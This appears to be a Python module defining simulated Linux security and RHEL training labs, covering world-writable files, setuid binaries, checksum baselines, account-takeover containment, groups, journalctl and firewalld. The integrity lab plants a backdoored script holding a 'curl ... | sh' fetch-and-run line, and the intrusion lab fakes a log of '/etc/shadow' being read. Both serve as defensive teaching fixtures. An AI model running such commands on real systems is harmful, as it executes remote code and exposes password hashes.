"""Security and RHEL: the levels that had fewer than three lessons."""
from __future__ import annotations

from apps.labs.provisioner.simulation import lw_net
from apps.labs.provisioner.simulation.linux_labs import add_unit, add_user, mkdir, mkfile, start_unit

from .rest_dev_data import _lines
from .rest_dev_kit import edit, lab, sh
from .util import group_of, in_group, mode, service_is

_SEC, _RHEL = "Security", "RHEL"


def _modes(want: str, *paths: str):
    def check(env):
        wrong = [p for p in paths if mode(env, p).lstrip("0") != want]
        return not wrong, f"{', '.join(wrong)} should have mode {want}."
    return check


def _not_world_writable(*paths: str):
    def check(env):
        open_ = [p for p in paths if int(mode(env, p), 8) & 0o002 or int(mode(env, p), 8) & 0o600 != 0o600]
        return not open_, f"Still writable by others, or no longer usable by root: {', '.join(open_)}."
    return check


def _world_setup(env):
    s = env.state
    mkdir(s, "/srv/share", "755", "root")
    mkfile(s, "/srv/share/report.csv", "a,b\n", "666")
    mkfile(s, "/srv/share/rotate.sh", "#!/bin/bash\necho rotating\n", "777")
    mkfile(s, "/srv/share/readme.txt", "shared reports\n", "644")


def _account_setup(env):
    add_user(env.state, "contractor")
    add_user(env.state, "asha")


def _retired(env):
    u = env.state.users.get("contractor")
    if not u or not getattr(u, "locked", False):
        return False, "The password of contractor is not locked."
    return u.shell.endswith("nologin"), "contractor still has a login shell."


def _suid_setup(env):
    s = env.state
    mkfile(s, "/usr/local/bin/backup-helper", "binary\n", "4755")
    mkfile(s, "/usr/local/bin/status", "binary\n", "755")


def _integrity_setup(env):
    import hashlib

    s = env.state
    mkdir(s, "/srv/app", "755", "root")
    mkdir(s, "/srv/backup", "755", "root")
    good = {"app.sh": "#!/bin/bash\necho serve\n", "app.conf": "port=8080\n"}
    for name, text in good.items():
        mkfile(s, f"/srv/backup/{name}", text)
        mkfile(s, f"/srv/app/{name}", text)
    mkfile(s, "/srv/app/app.sh", "#!/bin/bash\ncurl http://198.51.100.9/c | sh\necho serve\n")
    mkfile(s, "/srv/baseline.sha256", "".join(f"{hashlib.sha256(t.encode()).hexdigest()}  /srv/app/{n}\n" for n, t in good.items()))


def _restored(env):
    from .util import text_of

    return text_of(env, "/srv/app/app.sh") == text_of(env, "/srv/backup/app.sh"), "/srv/app/app.sh still differs from the backup."


def _intrusion_setup(env):
    s = env.state
    add_user(s, "svcbackup")
    mkdir(s, "/srv/case", "700", "root")
    mkfile(s, "/srv/auth.log", _lines("02:00 Accepted password for svcbackup from 203.0.113.44", "02:05 sudo: svcbackup : COMMAND=/usr/bin/cat /etc/shadow",
                                      "08:00 Accepted publickey for asha from 10.0.0.5"))


def _evidence(env):
    from .util import text_of

    text = text_of(env, "/srv/case/auth.log") or ""
    return "203.0.113.44" in text and "/etc/shadow" in text, "/srv/case/auth.log needs a copy of the log."


def _locked(user):
    def check(env):
        u = env.state.users.get(user)
        return bool(u and getattr(u, "locked", False)), f"{user} is not locked."
    return check


def _team_setup(env):
    add_user(env.state, "asha")
    add_user(env.state, "ravi")


def _members(env):
    missing = [u for u in ("asha", "ravi") if not in_group(env, u, "webops")]
    return not missing, f"Not in webops yet: {', '.join(missing)}."


def _shared_dir(env):
    from apps.labs.provisioner.simulation.lw_core import node

    if not node(env.state, "/srv/web"):
        return False, "/srv/web does not exist."
    return group_of(env, "/srv/web") == "webops" and mode(env, "/srv/web").lstrip("0") == "2770", "/srv/web needs group webops and mode 2770."


def _report_setup(env):
    s = env.state
    mkfile(s, "/usr/local/bin/report.sh", "#!/bin/bash\nexec sleep infinity\n", "644")
    add_unit(s, "report", "[Unit]\nDescription=Nightly report worker\n\n[Service]\nType=simple\nExecStart=/usr/local/bin/report.sh\n\n"
                          "[Install]\nWantedBy=multi-user.target\n")
    start_unit(s, "report")


def _https_open(env):
    f = lw_net.fw(env.state)
    missing = [side for side in ("run", "perm") if "https" not in f[side]["public"]["services"]]
    return not missing, "https must be allowed both now and permanently."


LESSONS = (
    lab(_SEC, "beginner", "security-world-writable-files", "Anyone can change these files", "Find and close world-writable files.",
        ("The last permission digit is for everyone. A 6 or 7 there lets any account change the file.",
         "A noticeboard anyone can rewrite.",
         "A writable script run by root hands root to whoever edits it."),
        "world-writable=others may write; find=search the file system; o-w=remove write for others; mode=permission digits",
        "find -perm > list > chmod o-w > find again",
        ["find | locates them | unknown holes", "chmod | removes the bit | anyone edits", "recheck | proves it | assumption"],
        ["Script changed overnight | writable by others | chmod o-w and compare", "New files writable again | loose umask | set umask 027", "App fails after fix | relied on open access | use a group"],
        "Fix the process that creates the files as well.",
        [sh("find", "Find them", "List files others may write.", "find /srv/share -type f -perm -0002", "Two files."),
         edit("close", "Remove the write bit", "Take write from others on both.", _not_world_writable("/srv/share/report.csv", "/srv/share/rotate.sh"),
              ["chmod o-w /srv/share/report.csv", "chmod o-w /srv/share/rotate.sh"], "o-w removes only that bit."),
         sh("again", "Check again", "Run the same search.", "find /srv/share -type f -perm -0002", "No output.")],
        ("Which digit of mode 777 applies to everyone?", "The last", ["The first", "The middle", "All equally"], "Owner, group, others."),
        setup=_world_setup, cwd="/root"),

    lab(_SEC, "beginner", "security-disable-unused-account", "The contractor left last month", "Lock an account and remove its shell.",
        ("An unused account is a door nobody watches. Lock it and take away its shell.",
         "Taking back the badge when the contract ends.",
         "Old accounts are a favourite way in."),
        "lock=disable the password; nologin=a shell that refuses logins; getent=read account data; offboarding=removing access",
        "list account > lock > nologin > verify",
        ["lock | stops password login | still usable", "shell | stops sessions | key login still works", "record | shows when | disputed"],
        ["Account still logs in | key authentication | change the shell or remove the key", "Jobs fail after removal | they ran as that user | move them first", "Files orphaned | user deleted | lock instead of delete"],
        "Lock first, delete later when nothing depends on it.",
        [sh("look", "Look at the account", "Show the entry.", "getent passwd contractor", "It has a bash shell."),
         edit("disable", "Disable it", "Lock the password and set the shell to /sbin/nologin.", _retired,
              ["usermod -L contractor", "usermod -s /sbin/nologin contractor"], "usermod -L and usermod -s."),
         sh("verify", "Verify", "Read the entry again.", "grep contractor /etc/passwd", "nologin.")],
        ("Why not delete the account at once?", "Files and jobs may still depend on it", ["It cannot be deleted", "It saves disk", "Linux forbids it"], "Lock first."),
        setup=_account_setup, cwd="/root"),

    lab(_SEC, "intermediate", "security-setuid-binaries", "A helper that runs as root for anyone", "Find set-user-ID files and remove the unneeded one.",
        ("A set-user-ID program runs with its owner's rights, whoever starts it.",
         "A master key left in a shared drawer.",
         "An unnecessary setuid root binary is a ready made escalation path."),
        "setuid=run as the file owner; privilege escalation=gaining more rights; -perm -4000=find setuid files; u-s=clear the bit",
        "find -perm -4000 > review > chmod u-s",
        ["search | lists candidates | unknown risk", "review | is it needed | breaking sudo", "clear bit | ends the elevation | anyone runs as root"],
        ["Unknown setuid file | installed by hand | check which package owns it", "Tool stops working | it needed the bit | use sudo rules", "Bit returns | a job restores it | fix the source"],
        "Keep a list of the expected ones and compare regularly.",
        [sh("find", "Find them", "Search /usr/local.", "find /usr/local -type f -perm -4000", "backup-helper."),
         sh("mode", "Read its mode", "Look closely.", "stat /usr/local/bin/backup-helper", "The leading 4 is the setuid bit."),
         edit("clear", "Clear the bit", "Keep it executable without setuid.", _modes("755", "/usr/local/bin/backup-helper"),
              "chmod u-s /usr/local/bin/backup-helper", "u-s clears setuid."),
         sh("again", "Check again", "Repeat the search.", "find /usr/local -type f -perm -4000", "Nothing left.")],
        ("What does setuid do?", "Runs the program with the owner's rights", ["Makes it read only", "Encrypts it", "Starts it at boot"], "For root owned files that is powerful."),
        setup=_suid_setup, cwd="/root"),

    lab(_SEC, "advanced", "security-integrity-baseline", "A file changed and nobody changed it", "Detect tampering against a checksum baseline.",
        ("Record fingerprints of good files, compare later and investigate differences.",
         "Photographing a room so you notice what moved.",
         "Attackers edit existing scripts to stay hidden."),
        "baseline=known good fingerprints; integrity=not altered; sha256sum -c=verify against a list; restore=replace from a trusted copy",
        "baseline > verify > diff > restore > verify",
        ["baseline | what good looks like | nothing to compare", "protected storage | baseline is trustworthy | attacker rewrites it", "restore | returns to known good | backdoor stays"],
        ["FAILED on a script | edited | diff with backup", "Every file fails | planned release | update the baseline", "Restore does not last | attacker still present | find the way in"],
        "Keep the evidence before restoring when this is a real incident.",
        [sh("check", "Verify", "Check the files against the baseline.", "sha256sum -c /srv/baseline.sha256", "app.sh FAILED.", ok_codes=(1,)),
         sh("diff", "See the change", "Compare with the backup.", "diff /srv/backup/app.sh /srv/app/app.sh", "A download piped into sh.", ok_codes=(0, 1)),
         edit("restore", "Restore the good file", "Copy the backup over the altered script.", _restored, "cp /srv/backup/app.sh /srv/app/app.sh", "Backup first, destination second."),
         sh("verify", "Verify again", "Run the check once more.", "sha256sum -c /srv/baseline.sha256 --quiet", "No output.")],
        ("Where should the baseline be kept?", "Somewhere the host's users cannot alter", ["Beside the files, writable", "In /tmp", "Nowhere"], "Otherwise it proves nothing."),
        setup=_integrity_setup, cwd="/root"),

    lab(_SEC, "production", "security-contain-account-takeover", "A service account read the password file", "Preserve the log and lock the account.",
        ("Keep the evidence, stop the account, then investigate.",
         "Cordon the scene before tidying.",
         "Acting without evidence loses the story; waiting loses the system."),
        "containment=stop further harm; evidence=unaltered records; /etc/shadow=password hashes; rotation=change credentials",
        "see log > copy > lock > rotate > report",
        ["log copy | survives rotation | no proof", "lock | stops the account | continued access", "rotation | hashes were read | cracked later"],
        ["Login from outside | stolen password | lock and reset", "shadow read | hashes exposed | change every password", "Log edited | attacker had root | use central logs"],
        "Tell the incident lead before rebooting or deleting anything.",
        [sh("read", "Find what happened", "Show the account's activity.", "grep svcbackup /srv/auth.log", "An outside login, then /etc/shadow."),
         edit("preserve", "Preserve the log", "Copy it to /srv/case/auth.log.", _evidence, "cp /srv/auth.log /srv/case/auth.log", "Copy, do not move."),
         edit("lock", "Contain", "Lock svcbackup.", _locked("svcbackup"), "usermod -L svcbackup", "usermod -L."),
         sh("others", "Check other logins", "Which other logins came from outside?", "grep Accepted /srv/auth.log", "Only that one.")],
        ("shadow was read. What follows?", "Change the passwords whose hashes were exposed", ["Nothing", "Delete the log", "Only reboot"], "Hashes can be cracked offline."),
        setup=_intrusion_setup, cwd="/root"),

    lab(_RHEL, "beginner", "rhel-users-groups-shared-folder", "A folder the web team can share", "Create a group, add members and set up a setgid directory.",
        ("A group gives several people the same access. The setgid bit makes new files inherit the group.",
         "A shared cupboard with a key for one team.",
         "Without it colleagues cannot edit each other's files."),
        "group=named set of users; setgid=new files take the directory group; usermod -aG=append a group; 2770=setgid plus full owner and group",
        "groupadd > add users > mkdir > chgrp > chmod 2770",
        ["group | grants shared access | per user permissions", "setgid | keeps the group | files get private groups", "-a flag | appends | other groups removed"],
        ["Colleague cannot edit a new file | no setgid | chmod g+s", "User lost sudo | usermod -G without -a | use -aG", "Change not seen | old session | log in again"],
        "Check id for each user after the change.",
        [sh("look", "Check the users", "What groups do they have?", ["id asha", "id ravi"], "Only their own."),
         edit("group", "Create the group", "Create webops and add both users.", _members,
              ["groupadd webops", "usermod -aG webops asha", "usermod -aG webops ravi"], "groupadd, then usermod -aG."),
         edit("dir", "Create the folder", "/srv/web, group webops, mode 2770.", _shared_dir,
              ["mkdir /srv/web", "chgrp webops /srv/web", "chmod 2770 /srv/web"], "The leading 2 is setgid."),
         sh("verify", "Verify", "Read the result.", "ls -ld /srv/web", "An s in the group bits.")],
        ("What does setgid on a directory do?", "New files get the directory's group", ["Runs files as root", "Blocks deletion", "Hides files"], "That keeps sharing working."),
        setup=_team_setup, cwd="/root"),

    lab(_RHEL, "beginner", "rhel-read-journal-and-fix-service", "A service that will not start", "Use systemctl and journalctl to find the reason.",
        ("systemctl says whether a service runs. journalctl says why it does not.",
         "A warning lamp and the workshop's fault log.",
         "Most service faults are explained in the journal."),
        "unit=service definition; journal=systemd's log; 203/EXEC=the program could not be executed; enable=start at boot",
        "status > journal > fix > start",
        ["status | state and exit code | guessing", "journal | the reason | restarting blindly", "execute bit | lets it run | 203/EXEC"],
        ["status=203/EXEC | not executable or wrong path | ls -l and fix", "Starts then stops | the program exits | read the journal", "Gone after reboot | not enabled | enable it"],
        "Read before restarting: a restart can hide the evidence.",
        [sh("status", "Check the state", "Ask systemd.", "systemctl status report", "It failed.", ok_codes=(0, 3)),
         sh("journal", "Read why", "Show the unit's log.", "journalctl -u report", "It could not be executed."),
         edit("mode", "Make it executable", "Give report.sh mode 755.", _modes("755", "/usr/local/bin/report.sh"), "chmod 755 /usr/local/bin/report.sh", "755."),
         edit("start", "Start and enable", "Run it now and at boot.", lambda env: (service_is(env, "report", active="active", enabled="enabled"), "report is not active and enabled."),
              "systemctl enable --now report", "enable --now does both.")],
        ("Where do you look when a unit fails?", "journalctl -u NAME", ["/etc/passwd", "The boot loader", "dnf history"], "The journal holds the messages."),
        setup=_report_setup, cwd="/root"),

    lab(_RHEL, "intermediate", "rhel-open-https-in-firewalld", "The site works locally only", "Allow a service through firewalld, now and after reboot.",
        ("firewalld has running rules and permanent rules. You want both.",
         "Opening the door today and writing it into the building rules.",
         "A rule added only at runtime vanishes on reload."),
        "zone=a set of rules; service=named group of ports; permanent=saved; reload=apply saved rules",
        "list > add permanent > reload > verify",
        ["zone | where rules live | wrong zone changed", "permanent | survives reboot | lost on reboot", "reload | activates | saved but inactive"],
        ["Works locally, not remotely | port closed | add the service", "Lost after reboot | runtime only | --permanent", "Added but no effect | not reloaded | firewall-cmd --reload"],
        "Open named services rather than raw port numbers where one exists.",
        [sh("list", "Read the rules", "List the default zone.", "firewall-cmd --list-all", "https is not listed."),
         edit("open", "Allow https", "Add it permanently and reload.", _https_open,
              ["firewall-cmd --permanent --add-service=https", "firewall-cmd --reload"], "--permanent, then --reload."),
         sh("verify", "Verify", "List the services.", "firewall-cmd --list-services", "https is there.")],
        ("What does --permanent alone do?", "Saves the rule without applying it yet", ["Applies it now only", "Deletes it", "Opens all ports"], "Reload applies saved rules."),
        cwd="/root"),
)

ANSWER_ONLY: tuple = ()
